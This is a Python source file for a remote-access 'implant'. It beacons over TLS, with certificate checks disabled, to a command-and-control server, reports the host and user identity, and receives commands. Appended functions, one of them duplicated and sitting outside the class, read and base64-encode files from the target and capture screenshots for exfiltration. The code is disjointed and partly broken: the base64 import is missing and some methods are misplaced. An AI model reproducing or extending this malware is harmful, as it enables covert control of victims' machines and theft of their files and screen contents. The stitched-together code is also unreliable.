import socket
import ssl
import json
import time
import platform
import os

print("🚀 OPTIMIZED IMPLANT - Minimal Resources")

class OptimizedImplant:
    def __init__(self):
        self.c2_host = 'localhost'
        self.c2_port = 8443
        self.beacon_interval = 30  # Longer intervals
        self.agent_id = f"OPT-{platform.node()}-{os.getenv('USERNAME', 'user')}"
    
    def single_beacon(self):
        """Single beacon attempt - no continuous loops"""
        try:
            print(f"[+] Beacon attempt to {self.c2_host}:{self.c2_port}")
            
            # Create SSL context
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            
            # Connect with timeout
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(10)
            ssl_sock = context.wrap_socket(sock, server_hostname=self.c2_host)
            ssl_sock.settimeout(10)
            
            ssl_sock.connect((self.c2_host, self.c2_port))
            
            # Send minimal info
            system_info = {
                'agent_id': self.agent_id,
                'hostname': platform.node(),
                'timestamp': time.time()
            }
            
            ssl_sock.send(json.dumps(system_info).encode())
            print(f"[+] Connected! ID: {self.agent_id}")
            
            # Wait for command
            data = ssl_sock.recv(1024)
            if data:
                command = json.loads(data.decode())
                print(f"[+] Received: {command}")
            
            # Clean close
            ssl_sock.close()
            print("[+] Beacon completed successfully")
            return True
            
        except socket.timeout:
            print("[-] Connection timeout")
            return False
        except Exception as e:
            print(f"[-] Beacon failed: {e}")
            return False
        finally:
            try:
                ssl_sock.close()
            except:
                pass
    
    def run(self):
        """Run with minimal resource usage"""
        beacon_count = 0
        max_beacons = 5  # Limit total beacons for testing
        
        while beacon_count < max_beacons:
            beacon_count += 1
            print(f"\n--- Beacon {beacon_count}/{max_beacons} ---")
            
            success = self.single_beacon()
            
            if beacon_count < max_beacons:
                print(f"[+] Waiting {self.beacon_interval} seconds...")
                time.sleep(self.beacon_interval)
        
        print(f"\n[+] Completed {max_beacons} beacons. Stopping.")

if __name__ == "__main__":
    implant = OptimizedImplant()
    implant.run()
def download_file(self, file_path):
    """Download file from target"""
    try:
        with open(file_path, 'rb') as f:
            file_data = f.read()
        return {
            'success': True,
            'file_data': base64.b64encode(file_data).decode(),
            'file_name': os.path.basename(file_path)
        }
    except Exception as e:
        return {'success': False, 'error': str(e)}
def download_file(self, file_path):
    try:
        with open(file_path, 'rb') as f:
            file_data = f.read()
        return {
            'success': True, 
            'file_data': base64.b64encode(file_data).decode(),
            'file_name': os.path.basename(file_path)
        }
    except Exception as e:
        return {'success': False, 'error': str(e)}
def take_screenshot(self):
    try:
        import pyautogui
        screenshot = pyautogui.screenshot()
        screenshot.save('screenshot.png')
        with open('screenshot.png', 'rb') as f:
            img_data = f.read()
        return {'success': True, 'screenshot': base64.b64encode(img_data).decode()}
    except Exception as e:
        return {'success': False, 'error': str(e)}